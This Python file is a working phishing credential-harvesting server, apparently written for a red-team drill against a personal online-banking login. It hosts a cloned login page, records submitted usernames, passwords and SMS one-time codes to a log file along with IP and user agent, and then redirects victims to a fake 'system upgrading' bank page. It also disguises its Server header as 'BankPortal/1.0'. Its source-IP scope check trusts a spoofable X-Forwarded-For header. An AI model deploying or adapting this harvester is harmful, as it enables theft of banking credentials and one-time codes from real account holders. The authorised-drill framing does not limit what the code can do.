#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
============================================================
 红队演练收集器 (Red-team Drill Collector) —— 仅供授权演练
------------------------------------------------------------
 * 用途：钓鱼演练落地数据收集（operator 已批准，2026-12-31）。
 * 数据：POST /collect 接收 username / password / sms_code 三字段，
         追加写入同目录 harvested.log（时间戳 + 来源 IP）。
 * 页面：GET /credential-harvest -> 返回同目录 login-page.html（若存在）
         GET /maintenance       -> 返回“系统升级中”占位页（表单提交后跳转目标）
         GET /（及其他路径）     -> 404
 * 数据处置：收集到的数据仅限演练评估使用，演练结束后必须立即销毁：
         python collector.py --wipe        # 删除 harvested.log
 * 监听：默认 0.0.0.0:80（与模板内不带端口的链接一致；
         Windows 监听 80 需管理员权限）。端口可用环境变量覆盖：
         COLLECTOR_PORT=8080 python collector.py（改端口后同步修改两个 HTML 里的链接）
 * 仅用 Python 标准库，无第三方依赖。
============================================================
"""

import ipaddress
import os
import re
import sys
import threading
from datetime import datetime
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
LOG_FILE = os.path.join(BASE_DIR, "harvested.log")
LOGIN_PAGE = os.path.join(BASE_DIR, "login-page.html")

HOST = "0.0.0.0"
PORT = int(os.environ.get("COLLECTOR_PORT") or os.environ.get("PORT") or "80")
MAX_BODY = 4096          # 请求体上限，防滥用
FIELDS = ("username", "password", "sms_code")

# 只允许演练出口网关（192.168.1.0/24）与本机回环提交，范围外来源仅记告警不收数据
ALLOWED_NETS = [ipaddress.ip_network("192.168.1.0/24"), ipaddress.ip_network("127.0.0.0/8")]

_log_lock = threading.Lock()


def _now() -> str:
    return datetime.now().strftime("%Y-%m-%d %H:%M:%S")


# “系统升级中”占位页（表单提交成功后的体面收尾页）
MAINTENANCE_HTML = """<!DOCTYPE html>
<html lang="zh-CN">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>系统升级中 - 个人网银</title>
<style>
  body { font-family:'Microsoft YaHei','PingFang SC',Arial,sans-serif; background:#f4f5f7;
         margin:0; display:flex; align-items:center; justify-content:center; height:100vh; }
  .card { background:#fff; border-radius:8px; box-shadow:0 2px 12px rgba(0,0,0,.08);
          padding:48px 56px; text-align:center; }
  .icon { font-size:44px; color:#c7000b; line-height:1; }
  h1 { font-size:20px; color:#333; margin:16px 0 8px; }
  p { color:#888; font-size:13px; margin:0; line-height:1.9; }
</style>
</head>
<body>
  <div class="card">
    <div class="icon">&#9888;</div>
    <h1>系统升级中</h1>
    <p>为提供更优质的服务，系统正在升级维护，预计 30 分钟后恢复。<br>给您带来不便，敬请谅解。</p>
  </div>
</body>
</html>"""


class CollectorHandler(BaseHTTPRequestHandler):
    server_version = "BankPortal/1.0"   # 伪装响应头，弱化演练资产指纹

    # ---------- 工具 ----------
    def _log_hit(self, text: str) -> None:
        with _log_lock:
            with open(LOG_FILE, "a", encoding="utf-8") as f:
                f.write(text + "\n")

    def _send(self, code, body=b"", content_type="text/html; charset=utf-8", headers=None):
        self.send_response(code)
        self.send_header("Content-Type", content_type)
        self.send_header("Content-Length", str(len(body)))
        for k, v in (headers or {}).items():
            self.send_header(k, v)
        self.end_headers()
        if body:
            self.wfile.write(body)

    def _send_html(self, code, html, headers=None):
        self._send(code, html.encode("utf-8"), "text/html; charset=utf-8", headers)

    def _404(self):
        self._send(404, b"404 Not Found", "text/plain; charset=utf-8")

    def _client_ip(self) -> str:
        # X-Forwarded-For 仅在演练反向代理存在时参考，取第一个值
        xff = self.headers.get("X-Forwarded-For", "")
        if xff:
            return xff.split(",")[0].strip()
        return self.client_address[0]

    def _in_scope(self, ip: str) -> bool:
        try:
            addr = ipaddress.ip_address(ip)
        except ValueError:
            return False
        return any(addr in net for net in ALLOWED_NETS)

    # ---------- POST /collect ----------
    def do_POST(self):
        if self.path.split("?")[0] != "/collect":
            self._404()
            return

        src_ip = self._client_ip()
        length = int(self.headers.get("Content-Length", "0") or 0)
        raw = self.rfile.read(min(length, MAX_BODY)).decode("utf-8", errors="replace") if length else ""

        # 常规：application/x-www-form-urlencoded（login-page.html 走这条）
        data = {k: v[0] for k, v in parse_qs(raw, keep_blank_values=True).items()}

        # 容错：若前端改成 multipart/form-data 也能取到字段
        ctype = self.headers.get("Content-Type", "")
        if not data and "multipart/form-data" in ctype:
            data = {m.group(1): m.group(2) for m in
                    re.finditer(r'name="([^"]+)"\r?\n\r?\n(.*?)\r?\n', raw)}

        record = {k: data.get(k, "") for k in FIELDS}

        if not self._in_scope(src_ip):
            # 演练范围外来源：只记录告警行，不记录字段内容
            self._log_hit("[REJECT-OUT-OF-SCOPE] time={t} src_ip={ip} path={p}".format(
                t=_now(), ip=src_ip, p=self.path))
            self._send(403, b"403 Forbidden", "text/plain; charset=utf-8")
            return

        self._log_hit(
            "[HIT] time={t} src_ip={ip} ua={ua} username={u!r} password={p!r} sms_code={s!r}".format(
                t=_now(), ip=src_ip, ua=self.headers.get("User-Agent", "-"),
                u=record["username"], p=record["password"], s=record["sms_code"]))

        # 提交后跳转“系统升级中”占位页（相对路径，任意 host/port 均可用）
        self._send(302, b"", "text/html; charset=utf-8", {"Location": "/maintenance"})

    # ---------- GET 路由 ----------
    def do_GET(self):
        path = self.path.split("?")[0]
        if path == "/credential-harvest":
            # 邮件按钮落地页：托管同目录的 login-page.html
            if os.path.isfile(LOGIN_PAGE):
                with open(LOGIN_PAGE, "rb") as f:
                    self._send(200, f.read())
            else:
                self._404()
        elif path == "/maintenance":
            self._send_html(200, MAINTENANCE_HTML)
        else:
            # 规格要求：GET / 返回 404（其他未定义路径同样 404）
            self._404()

    def log_message(self, fmt, *args):
        # 控制台简明访问日志（不写入 harvested.log，保持凭据记录干净）
        sys.stdout.write("[%s] %s - %s\n" % (
            datetime.now().strftime("%H:%M:%S"), self.client_address[0], fmt % args))


def main():
    if "--wipe" in sys.argv:
        # 演练结束：销毁收集数据
        if os.path.isfile(LOG_FILE):
            os.remove(LOG_FILE)
            print("[wipe] 已销毁 %s（演练数据清理完成）" % LOG_FILE)
        else:
            print("[wipe] %s 不存在，无需清理" % LOG_FILE)
        return

    httpd = ThreadingHTTPServer((HOST, PORT), CollectorHandler)
    httpd.daemon_threads = True
    print("[drill-collector] 监听 http://%s:%d  (POST /collect -> %s)" % (HOST, PORT, LOG_FILE))
    print("[drill-collector] 路由：GET /credential-harvest | GET /maintenance | GET / -> 404")
    print("[drill-collector] 提醒：数据仅限演练评估使用，结束后执行 `python collector.py --wipe` 销毁。")
    try:
        httpd.serve_forever()
    except KeyboardInterrupt:
        httpd.server_close()
        print("[drill-collector] stopped.")


if __name__ == "__main__":
    if sys.platform == "win32":
        try:
            sys.stdout.reconfigure(encoding="utf-8", errors="replace")
        except Exception:
            pass
    main()
